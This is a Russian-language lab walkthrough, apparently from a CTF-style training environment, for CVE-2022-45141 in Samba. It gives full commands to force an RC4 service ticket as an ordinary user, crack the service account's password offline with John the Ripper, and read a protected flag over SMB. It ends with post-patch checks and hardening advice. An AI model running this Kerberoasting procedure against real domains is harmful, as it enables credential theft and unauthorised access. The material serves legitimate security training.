# CVE-2022-45141: RC4-downgrade и офлайн-подбор

`svcflag` имеет SPN `HTTP/flag.lab.test` и `msDS-SupportedEncryptionTypes=24` — AES128 + AES256 без RC4. Уязвимый Heimdal-built Samba 4.15.5 всё равно может выдать RC4-HMAC service ticket.

Полученный билет позволяет проверять пароли офлайн. Для наглядности используется слабый пароль `Summer2022!` и словарь из четырёх слов.

## Автоматический запуск

```bash
python lab.py attack 2
```

`lab.py` получает билет, проверяет маркер `$krb5tgs$23$`, запускает John Jumbo на CPU, выполняет `kinit` для `svcflag` и читает второй флаг через Kerberos SMB.

## Ручной запуск

1. Получить service ticket от имени обычного `student`:

   ```bash
   docker compose run --rm -T attacker-roast sh -c '
     printf "%s\n" "$PASSWORD" | KRB5CCNAME=/artifacts/student.ccache \
       kinit -f -r 7d student@LAB.TEST
     DC_IP=$(getent ahostsv4 dc1.lab.test | awk "NR==1 {print \$1}")
     KRB5CCNAME=/artifacts/student.ccache GetUserSPNs.py \
       -k -no-pass -dc-host dc1.lab.test -dc-ip "$DC_IP" \
       -request-user svcflag -outputfile /artifacts/roast.txt \
       "LAB.TEST/student"
   '
   ```

2. Убедиться, что `/artifacts/roast.txt` начинается с `$krb5tgs$23$`, и подобрать пароль:

   ```bash
   docker compose run --rm -T john best \
     --format=krb5tgs \
     --wordlist=/scenario/wordlist.txt \
     --pot=/work/john.pot \
     /work/roast.txt
   ```

3. Аутентифицироваться как `svcflag` и прочитать флаг:

   ```bash
   python lab.py shell 2
   printf '%s\n' "$SVC_PASSWORD" | kinit "$SVC_PRINCIPAL"
   smbclient //dc1.lab.test/protected \
     --use-kerberos=required \
     --use-krb5-ccache=/artifacts/svcflag.ccache \
     -c 'get flag.txt -'
   ```

Ожидаемый флаг:

```text
FLAG{cve45141_second_flag}
```

## После обновления

`python lab.py verify-fixed` повторяет запрос с `-no-rc4` и ожидает AES service ticket (`$krb5tgs$18$`; допустим также AES128 `$krb5tgs$17$`). John по-прежнему находит слабый пароль: CVE исправлена, а небезопасная конфигурация осталась.

Поэтому кроме обновления нужны стойкий уникальный пароль или gMSA там, где применимо, минимальные привилегии и удаление ненужных SPN. Сама настройка `msDS-SupportedEncryptionTypes=24` не является workaround для уязвимой версии.

Источник: [описание Samba](https://www.samba.org/samba/security/CVE-2022-45141.html).
